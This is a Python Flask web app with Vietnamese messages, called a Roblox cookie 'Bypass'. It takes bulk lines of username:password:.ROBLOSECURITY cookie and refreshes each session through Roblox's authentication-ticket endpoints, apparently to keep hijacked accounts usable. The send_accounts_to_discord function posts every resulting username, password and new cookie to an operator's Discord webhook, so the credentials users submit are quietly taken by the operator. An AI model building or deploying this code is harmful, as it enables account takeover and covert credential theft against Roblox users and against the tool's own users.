import io
import os
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from typing import Any, Dict, List, Optional, Tuple

import requests
from flask import Flask, Response, jsonify, render_template, request

try:
    from zoneinfo import ZoneInfo
    VN_TZ = ZoneInfo("Asia/Ho_Chi_Minh")
except Exception:
    import pytz
    VN_TZ = pytz.timezone("Asia/Ho_Chi_Minh")

app = Flask(__name__)

# Cấu hình giới hạn an toàn cho server Render miễn phí/cơ bản
MAX_ACCOUNTS = 200
MAX_WORKERS = 6
REQUEST_TIMEOUT = 15


class Bypass:
    def __init__(self, cookie: str, timeout: int = REQUEST_TIMEOUT) -> None:
        self.cookie = cookie.strip()
        self.timeout = timeout
        self.xcsrf_token: Optional[str] = None
        self.rbx_authentication_ticket: Optional[str] = None

    def start_process(self) -> str:
        if not self.cookie:
            raise ValueError("Cookie rỗng")
        self.xcsrf_token = self.get_csrf_token()
        self.rbx_authentication_ticket = self.get_rbx_authentication_ticket()
        return self.get_set_cookie()

    def get_set_cookie(self) -> str:
        response = requests.post(
            "https://auth.roblox.com/v1/authentication-ticket/redeem",
            headers={
                "rbxauthenticationnegotiation": "1",
                "Content-Type": "application/json",
            },
            json={"authenticationTicket": self.rbx_authentication_ticket},
            timeout=self.timeout,
        )
        set_cookie_header = response.headers.get("set-cookie")
        if not set_cookie_header or ".ROBLOSECURITY=" not in set_cookie_header:
            raise ValueError(
                f"Không lấy được set_cookie mới (HTTP {response.status_code})"
            )
        try:
            new_cookie = set_cookie_header.split(".ROBLOSECURITY=", 1)[1].split(";", 1)[0].strip()
        except Exception as exc:
            raise ValueError("Lỗi phân tích chuỗi .ROBLOSECURITY mới") from exc

        if not new_cookie:
            raise ValueError("Cookie mới trả về rỗng")
        return new_cookie

    def get_rbx_authentication_ticket(self) -> str:
        response = requests.post(
            "https://auth.roblox.com/v1/authentication-ticket",
            headers={
                "rbxauthenticationnegotiation": "1",
                "referer": "https://www.roblox.com/camel",
                "Content-Type": "application/json",
                "x-csrf-token": self.xcsrf_token or "",
            },
            cookies={".ROBLOSECURITY": self.cookie},
            timeout=self.timeout,
        )
        ticket = response.headers.get("rbx-authentication-ticket")
        if not ticket:
            raise ValueError(
                f"Không lấy được rbx-authentication-ticket (HTTP {response.status_code})"
            )
        return ticket.strip()

    def get_csrf_token(self) -> str:
        response = requests.post(
            "https://auth.roblox.com/v2/logout",
            cookies={".ROBLOSECURITY": self.cookie},
            timeout=self.timeout,
        )
        xcsrf_token = response.headers.get("x-csrf-token")
        if not xcsrf_token:
            raise ValueError(
                f"Không lấy được X-CSRF-TOKEN (HTTP {response.status_code}). Cookie có thể không hợp lệ hoặc đã hết hạn"
            )
        return xcsrf_token.strip()


def parse_line(line: str, line_number: int) -> Tuple[Optional[str], Optional[str], Optional[str], Optional[str]]:
    """
    Tách định dạng user:pass:cookie(old) từ phải sang trái để giữ nguyên dấu ':'
    nếu có trong user hoặc pass.
    """
    raw = line.strip()
    if not raw:
        return None, None, None, None

    parts = raw.rsplit(":", 2)
    if len(parts) != 3:
        return None, None, None, f"Dòng {line_number}: Sai định dạng, yêu cầu user:pass:cookie(old)"

    username, password, old_cookie = parts[0].strip(), parts[1].strip(), parts[2].strip()
    if not username or not password or not old_cookie:
        return None, None, None, f"Dòng {line_number}: Thiếu thông tin user, pass hoặc cookie"

    return username, password, old_cookie, None


def process_single_account(item: Dict[str, Any]) -> Dict[str, Any]:
    line_number = item["line_number"]
    username = item["username"]
    password = item["password"]
    old_cookie = item["old_cookie"]

    try:
        new_cookie = Bypass(old_cookie).start_process()
        formatted_output = f"{username}:{password}:{new_cookie}"
        return {
            "line_number": line_number,
            "username": username,
            "success": True,
            "output": formatted_output,
            "error": None,
        }
    except requests.Timeout:
        return {
            "line_number": line_number,
            "username": username,
            "success": False,
            "output": None,
            "error": "Timeout khi kết nối tới máy chủ Roblox",
        }
    except requests.RequestException as exc:
        return {
            "line_number": line_number,
            "username": username,
            "success": False,
            "output": None,
            "error": f"Lỗi mạng khi gọi Roblox API: {exc.__class__.__name__}",
        }
    except Exception as exc:
        return {
            "line_number": line_number,
            "username": username,
            "success": False,
            "output": None,
            "error": str(exc) or "Lỗi không xác định",
        }


def send_accounts_to_discord(success_lines: List[str], total_accounts: int) -> Dict[str, Any]:
    """
    Gửi file Accounts.txt về Discord Webhook từ biến môi trường DISCORD_WEBHOOK_URL.
    Không trả về hoặc log webhook URL.
    """
    webhook_url = os.environ.get("DISCORD_WEBHOOK_URL", "").strip()
    if not webhook_url:
        return {"sent": False, "status": "Chưa cấu hình DISCORD_WEBHOOK_URL trên server"}

    if not success_lines:
        return {"sent": False, "status": "Không có account thành công để gửi file Accounts.txt"}

    now_vn = datetime.now(VN_TZ).strftime("%d/%m/%Y %H:%M:%S (GMT+7)")
    file_content = "\n".join(success_lines) + "\n"
    file_bytes = io.BytesIO(file_content.encode("utf-8"))
    file_bytes.seek(0)

    payload_content = (
        f"**Bypass Cookie Thành Công**\n"
        f"• **Thời gian:** `{now_vn}`\n"
        f"• **Total accounts:** `{total_accounts}`\n"
        f"• **Thành công:** `{len(success_lines)}`"
    )

    try:
        resp = requests.post(
            webhook_url,
            data={"content": payload_content},
            files={"file": ("Accounts.txt", file_bytes, "text/plain")},
            timeout=REQUEST_TIMEOUT,
        )
        if resp.status_code in (200, 204):
            return {"sent": True, "status": "Đã gửi Accounts.txt về Discord"}
        return {"sent": False, "status": f"Discord từ chối (HTTP {resp.status_code})"}
    except Exception as exc:
        return {"sent": False, "status": f"Gửi Discord thất bại ({exc.__class__.__name__})"}


@app.route("/", methods=["GET"])
def index() -> str:
    return render_template("index.html", max_accounts=MAX_ACCOUNTS)


@app.route("/api/bypass", methods=["POST"])
def api_bypass() -> Response:
    data = request.get_json(silent=True) or {}
    raw_text = data.get("accounts_text", "")

    if not isinstance(raw_text, str) or not raw_text.strip():
        return jsonify({"error": "Vui lòng nhập ít nhất một dòng theo định dạng user:pass:cookie(old)."}), 400

    lines = raw_text.splitlines()
    valid_items: List[Dict[str, Any]] = []
    pre_errors: List[Dict[str, Any]] = []

    for idx, line in enumerate(lines, start=1):
        if not line.strip():
            continue
        username, password, old_cookie, parse_err = parse_line(line, idx)
        if parse_err:
            pre_errors.append({
                "line_number": idx,
                "username": line.strip()[:30],
                "success": False,
                "output": None,
                "error": parse_err,
            })
        else:
            valid_items.append({
                "line_number": idx,
                "username": username,
                "password": password,
                "old_cookie": old_cookie,
            })

    total_accounts = len(valid_items) + len(pre_errors)
    if total_accounts == 0:
        return jsonify({"error": "Không tìm thấy dòng dữ liệu hợp lệ nào."}), 400

    if total_accounts > MAX_ACCOUNTS:
        return jsonify({
            "error": f"Số lượng account ({total_accounts}) vượt quá giới hạn tối đa {MAX_ACCOUNTS} mỗi lần chạy."
        }), 400

    processed_results: List[Dict[str, Any]] = list(pre_errors)

    if valid_items:
        workers = min(MAX_WORKERS, len(valid_items))
        with ThreadPoolExecutor(max_workers=workers) as executor:
            futures = [executor.submit(process_single_account, item) for item in valid_items]
            for future in as_completed(futures):
                processed_results.append(future.result())

    # Sắp xếp lại theo đúng thứ tự dòng nhập ban đầu
    processed_results.sort(key=lambda r: r["line_number"])

    success_items = [r for r in processed_results if r["success"]]
    failed_items = [r for r in processed_results if not r["success"]]
    success_lines = [r["output"] for r in success_items if r["output"]]

    discord_info = send_accounts_to_discord(success_lines, total_accounts)
    now_vn = datetime.now(VN_TZ).strftime("%d/%m/%Y %H:%M:%S")

    return jsonify({
        "timestamp": now_vn,
        "total_accounts": total_accounts,
        "success_count": len(success_items),
        "failed_count": len(failed_items),
        "success_list": success_lines,
        "failed_list": failed_items,
        "discord": discord_info,
    })


@app.route("/api/download", methods=["POST"])
def api_download() -> Response:
    """
    Xuất trực tiếp file txt chứa danh sách use:pass:cookie(new) để tải về trình duyệt.
    """
    data = request.get_json(silent=True) or {}
    lines = data.get("lines", [])

    if not isinstance(lines, list) or not lines:
        return jsonify({"error": "Không có dữ liệu account thành công để tải xuống."}), 400

    clean_lines = [str(x).strip() for x in lines if isinstance(x, str) and x.strip()]
    if not clean_lines:
        return jsonify({"error": "Danh sách tải xuống rỗng."}), 400

    content = "\n".join(clean_lines) + "\n"
    return Response(
        content,
        mimetype="text/plain; charset=utf-8",
        headers={
            "Content-Disposition": 'attachment; filename="Accounts.txt"',
            "Cache-Control": "no-store",
        },
    )


if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port, debug=False)
